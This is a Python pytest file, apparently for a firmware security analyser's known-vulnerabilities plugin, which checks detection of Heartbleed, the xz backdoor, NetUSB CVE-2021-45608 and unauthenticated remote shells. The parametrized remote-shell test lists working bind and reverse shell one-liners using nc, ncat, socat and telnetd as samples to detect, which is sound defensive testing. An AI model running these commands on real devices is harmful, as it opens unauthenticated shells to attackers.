import json
from io import FileIO
from pathlib import Path

import pytest

from plugins.analysis.hash.code.hash import AnalysisPlugin as HashPlugin
from plugins.analysis.known_vulnerabilities.code.known_vulnerabilities import AnalysisPlugin
from plugins.analysis.software_components.code.software_components import AnalysisPlugin as SoftwarePlugin

TEST_DATA_DIR = Path(__file__).parent / 'data'


@pytest.mark.AnalysisPluginTestConfig(plugin_class=AnalysisPlugin)
class TestAnalysisPluginsKnownVulnerabilities:
    _software_components_result = json.loads((TEST_DATA_DIR / 'sc.json').read_text())

    def test_process_object_yara(self, analysis_plugin):
        dependencies = {
            'file_hashes': HashPlugin.Schema(md5='1234', sha256='1234'),
            'software_components': SoftwarePlugin.Schema(software_components=[]),
        }
        results = analysis_plugin.analyze(FileIO(str(TEST_DATA_DIR / 'testfile')), {}, dependencies)
        summary = analysis_plugin.summarize(results)
        tags = analysis_plugin.get_tags(results, summary)
        vulns_by_name = {v.name: v for v in results.vulnerabilities}
        tags_by_name = {t.name: t for t in tags}

        assert len(results.vulnerabilities) == 2, 'incorrect number of vulnerabilities'
        assert 'DLink_Bug' in vulns_by_name, 'test match not found'
        assert vulns_by_name['DLink_Bug'].score == 'high', 'incorrect or no score found in meta data'

        assert 'DLink_Bug' in summary
        assert 'DLink_Bug' in tags_by_name
        assert tags_by_name['DLink_Bug'].propagate

    def test_process_object_software(self, analysis_plugin):
        dependencies = {
            'file_hashes': HashPlugin.Schema(md5='1234', sha256='1234'),
            'software_components': SoftwarePlugin.Schema(**self._software_components_result['result']),
        }
        results = analysis_plugin.analyze(FileIO(str(TEST_DATA_DIR / 'empty')), {}, dependencies)
        summary = analysis_plugin.summarize(results)
        vulns_by_name = {v.name: v for v in results.vulnerabilities}

        assert len(results.vulnerabilities) == 1, 'incorrect number of vulnerabilities found'
        assert 'Heartbleed' in vulns_by_name, 'test match not found'
        assert 'Heartbleed' in summary
        assert vulns_by_name['Heartbleed'].score == 'high', 'incorrect or no score found in meta data'

    def test_process_object_software_wrong_version(self, analysis_plugin):
        software_components_result = {**self._software_components_result['result']}
        software_components_result['software_components'][0]['versions'] = ['0.9.8', '1.0.0']
        dependencies = {
            'file_hashes': HashPlugin.Schema(md5='1234', sha256='1234'),
            'software_components': SoftwarePlugin.Schema(**software_components_result),
        }
        results = analysis_plugin.analyze(FileIO(str(TEST_DATA_DIR / 'empty')), {}, dependencies)
        summary = analysis_plugin.summarize(results)

        assert len(results.vulnerabilities) == 0
        assert len(summary) == 0

    def test_process_object_hash(self, analysis_plugin):
        dependencies = {
            'file_hashes': HashPlugin.Schema(
                md5='1234',
                sha256='7579d10e812905e134cf91ad8eef7b08f87f6f8c8e004ebefa441781fea0ec4a',
            ),
            'software_components': SoftwarePlugin.Schema(software_components=[]),
        }
        results = analysis_plugin.analyze(FileIO(str(TEST_DATA_DIR / 'empty')), {}, dependencies)
        summary = analysis_plugin.summarize(results)
        tags = analysis_plugin.get_tags(results, summary)
        vulns_by_name = {v.name: v for v in results.vulnerabilities}
        tags_by_name = {t.name: t for t in tags}

        assert len(results.vulnerabilities) == 1
        assert 'Netgear_CGI' in vulns_by_name
        assert vulns_by_name['Netgear_CGI'].score == 'medium'

        assert 'Netgear_CGI' in tags_by_name
        assert not tags_by_name['Netgear_CGI'].propagate

    def test_netusb_vulnerable(self, analysis_plugin):
        test_path = TEST_DATA_DIR / 'netusb_vulnerable.elf'
        result = analysis_plugin._check_netusb_vulnerability(str(test_path))
        vulns_by_name = {v.name: v for v in result}
        assert len(result) == 1
        assert 'CVE-2021-45608' in vulns_by_name
        assert vulns_by_name['CVE-2021-45608'].additional_data['is_vulnerable'] is True

    def test_netusb_not_vulnerable(self, analysis_plugin):
        test_path = TEST_DATA_DIR / 'netusb_not_vulnerable.elf'
        result = analysis_plugin._check_netusb_vulnerability(str(test_path))
        vulns_by_name = {v.name: v for v in result}
        assert len(result) == 1
        assert 'CVE-2021-45608' in vulns_by_name
        assert vulns_by_name['CVE-2021-45608'].additional_data['is_vulnerable'] is False

    def test_netusb_error(self, analysis_plugin):
        test_path = TEST_DATA_DIR / 'testfile'
        result = analysis_plugin._check_netusb_vulnerability(str(test_path))
        assert len(result) == 0

    def test_xz_backdoor_1st(self, analysis_plugin):
        dependencies = {
            'file_hashes': HashPlugin.Schema(md5='1234', sha256='1234'),
            'software_components': SoftwarePlugin.Schema(software_components=[]),
        }
        results = analysis_plugin.analyze(FileIO(str(TEST_DATA_DIR / 'xz_backdoor_test_file')), {}, dependencies)
        summary = analysis_plugin.summarize(results)
        vulns_by_name = {v.name: v for v in results.vulnerabilities}
        assert 'xz_backdoor' in vulns_by_name
        assert 'xz_backdoor' in summary

    def test_xz_backdoor_2nd(self, analysis_plugin):
        dependencies = {
            'file_hashes': HashPlugin.Schema(md5='1234', sha256='1234'),
            'software_components': SoftwarePlugin.Schema(
                software_components=[{'name': 'liblzma', 'versions': ['5.6.1'], 'rule': '', 'matching_strings': []}]
            ),
        }
        results = analysis_plugin.analyze(FileIO(str(TEST_DATA_DIR / 'empty')), {}, dependencies)
        summary = analysis_plugin.summarize(results)
        vulns_by_name = {v.name: v for v in results.vulnerabilities}

        assert 'XZ Backdoor' in vulns_by_name
        assert 'XZ Backdoor' in summary

    @pytest.mark.parametrize(
        'content',
        [
            b'/sbin/telnetd -l /bin/sh\x00',
            b'busybox telnetd -p 2323 -l /bin/ash &\n',
            b'utelnetd -l/bin/sh -d\n',
            b'telnetd -l "/bin/sh" -F\n',
            'telnetd -l /bin/sh\x00'.encode('utf-16-le'),
            b'nc -lp 4444 -e /bin/sh\n',
            b'ncat -l 4444 -c bash\n',
            b'socat tcp-l:1234,reuseaddr,fork exec:/bin/sh,pty\n',
            b'nc -e /bin/sh',
            b'nc -e /bin/sh 1.2.3.4 4444\n',
            b'nc -lpe /bin/sh 4444\n',
            b'ncat -l 4444 --exec /bin/sh\n',
            b'ncat -l 4444 --sh-exec=bash\n',
            b'socat TCP-LISTEN:1234,reuseaddr,fork EXEC:/bin/sh,pty,stderr\n',
            b'in.telnetd -l /bin/hush\n',
        ],
    )
    def test_unauthenticated_remote_shell(self, analysis_plugin, tmp_path, content):
        assert 'Unauthenticated_Remote_Shell' in self._get_vulnerability_names(analysis_plugin, tmp_path, content)

    @pytest.mark.parametrize(
        'content',
        [
            b'telnetd -l /bin/login\n',
            b'/usr/sbin/telnetd -p 23\n',
            b'telnetd\x00\t-l LOGIN\tExec LOGIN on connect (default /bin/sh)\x00',
            b'telnetd -l /bin/shutdown\n',
            b'::respawn:/sbin/getty -L ttyS0 115200 -l /bin/sh\n',
            b'sync -c /bin/sh\n',
            b'nc -l -p 1234 > /tmp/fw.bin\n',
            b'killall telnetd && /sbin/getty -L ttyS0 -l /bin/sh\n',
            b'busybox telnetd; getty -l /bin/sh\n',
            b'nc -z 127.0.0.1 80 && [ -e /bin/sh ]\n',
            b'nc -l -p 8080 | grep -c sh\n',
            b'socat -u FILE:/tmp/a STDOUT; exec:sh\n',
            b'telnetd -l /bin/sh-login\n',
            b'telnetd_foo -l /bin/sh\n',
        ],
    )
    def test_unauthenticated_remote_shell_no_match(self, analysis_plugin, tmp_path, content):
        assert 'Unauthenticated_Remote_Shell' not in self._get_vulnerability_names(analysis_plugin, tmp_path, content)

    @staticmethod
    def _get_vulnerability_names(analysis_plugin, tmp_path: Path, content: bytes) -> set[str]:
        test_file = tmp_path / 'test_file'
        test_file.write_bytes(content)
        dependencies = {
            'file_hashes': HashPlugin.Schema(md5='1234', sha256='1234'),
            'software_components': SoftwarePlugin.Schema(software_components=[]),
        }
        with FileIO(str(test_file)) as file_handle:
            results = analysis_plugin.analyze(file_handle, {}, dependencies)
        return {v.name for v in results.vulnerabilities}
